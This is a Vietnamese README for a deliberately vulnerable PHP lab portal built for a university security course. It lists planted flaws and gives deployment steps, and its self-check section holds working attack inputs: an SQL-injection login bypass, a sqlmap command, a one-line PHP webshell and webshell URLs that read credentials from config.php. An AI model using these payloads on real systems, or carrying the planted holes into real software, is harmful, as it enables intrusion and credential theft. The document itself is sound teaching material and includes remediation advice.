# SecureCorp Vulnerable Portal — Lab Đánh giá An ninh mạng

Web app mô phỏng cổng thông tin nhân viên của công ty giả định "SecureCorp",
chứa chuỗi lỗ hổng (vulnerability chain) được cài đặt có chủ đích, dùng cho
bài tập lớn học phần Đánh giá An ninh mạng. **Chỉ triển khai trong môi trường
lab cô lập (isolated/air-gapped network), không được public ra Internet thật.**

## 1. Vulnerability Chain (ánh xạ MITRE ATT&CK)

| # | Lỗ hổng | File | MITRE Technique |
|---|---|---|---|
| 1 | SQL Injection (auth bypass + data dump) | `login.php` | T1190 |
| 2 | Weak password hashing (MD5) | `db/init.sql` | T1110.002 |
| 3 | IDOR | `admin/profile.php` | hỗ trợ T1078 |
| 4 | Unrestricted File Upload → RCE | `admin/upload.php` | T1505.003 |
| 5 | Credentials in files (LDAP service account) | `config.php` | T1552.001 |

## 2. Cách triển khai

### Phương án A — Dùng Docker (nhanh, để test chain trước khi đưa vào lab VM thật)

Yêu cầu: máy đã cài Docker + Docker Compose.

```bash
cd vulnweb
docker compose up -d --build
```

Truy cập: `http://<IP_máy_bạn>/` — mặc định MySQL sẽ tự import `db/init.sql`.

Kiểm tra log nếu lỗi:
```bash
docker compose logs -f web
docker compose logs -f db
```

### Phương án B — Deploy trực tiếp lên Ubuntu Server trong VMware (đúng kiến trúc DMZ thật của lab)

Thực hiện trên VM Ubuntu Server đã nối vào VMnet2 (DMZ), IP tĩnh `10.10.10.10`.

```bash
sudo apt update
sudo apt install apache2 php libapache2-mod-php php-mysqli mysql-server -y

# Copy toàn bộ nội dung thư mục html/ vào webroot
sudo cp -r html/* /var/www/html/
sudo chown -R www-data:www-data /var/www/html/
sudo chmod -R 775 /var/www/html/uploads

# Import database
sudo mysql < db/init.sql

# QUAN TRỌNG: cho phép PHP thực thi trong thư mục uploads (tạo điều kiện RCE)
sudo cp docker/apache-config.conf /etc/apache2/conf-enabled/uploads.conf
sudo systemctl restart apache2

# Trong config.php, đổi $db_host từ "db" thành "localhost"
sudo sed -i 's/\$db_host = "db"/\$db_host = "localhost"/' /var/www/html/config.php
```

Đặt IP tĩnh (netplan) để khớp sơ đồ lab:
```yaml
# /etc/netplan/00-installer-config.yaml
network:
  ethernets:
    ens33:
      addresses: [10.10.10.10/24]
      gateway4: 10.10.10.1
      nameservers:
        addresses: [8.8.8.8]
  version: 2
```
```bash
sudo netplan apply
```

## 3. Kiểm thử nhanh (Red Team self-check trước khi demo)

**Bước 1 — SQLi bypass login:**
```
Username: admin'-- -
Password: (bất kỳ)
```

**Bước 2 — SQLi dump data (dùng sqlmap):**
```bash
sqlmap -u "http://10.10.10.10/login.php" \
  --data="username=admin&password=test" \
  -p username --dbs --batch
```

**Bước 3 — Upload webshell (sau khi đã login admin):**

Tạo file `shell.php`:
```php
<?php system($_GET['cmd']); ?>
```
Upload qua `/admin/upload.php`, sau đó truy cập:
```
http://10.10.10.10/uploads/shell.php?cmd=id
```

**Bước 4 — Đọc config.php lấy credential pivot:**
```
http://10.10.10.10/uploads/shell.php?cmd=cat+../../config.php
```
→ Thu được `LDAP_SVC_USER` / `LDAP_SVC_PASS` để dùng ở Giai đoạn 3 (pivot sang AD qua port 389).

**Bước 5 — IDOR:**
```
http://10.10.10.10/admin/profile.php?id=1
http://10.10.10.10/admin/profile.php?id=2   (đổi id để xem user khác)
```

## 4. Lưu ý khi đưa vào báo cáo

- Mỗi bước khai thác ở trên nên được chụp màn hình (request/response từ Burp,
  output sqlmap, output webshell) để làm Proof of Concept trong Chương 6.
- Credential `svc_webmail@securecorp.local` lấy được ở Bước 4 chính là điểm nối
  sang Chương 7 (pivot + AD attack) — nhớ tạo đúng user này trong AD thật ở DC
  (10.10.20.10) để chain hoạt động liền mạch.
- Phần Remediation (Chương 10) nên đề cập: dùng prepared statement, đổi MD5 →
  bcrypt/argon2, validate file upload (whitelist extension + MIME + random
  filename + chặn execute PHP trong thư mục upload), kiểm tra authorization
  theo user_id ở profile.php, không hardcode credential trong file nguồn
  (dùng biến môi trường / secret manager).

## 5. Nâng độ khó (tùy chọn, nếu nhóm muốn điểm cao hơn)

- Thêm JWT `alg: none` ở 1 API riêng (Broken Authentication) để có 1 nhánh tấn
  công song song không qua SQLi.
- Để lộ `.git/` trong webroot để sinh viên demo thêm 1 hướng OSINT/source leak.
- Thêm rate-limiting giả (dễ bypass bằng đổi header X-Forwarded-For) để demo
  thêm kỹ thuật bypass.
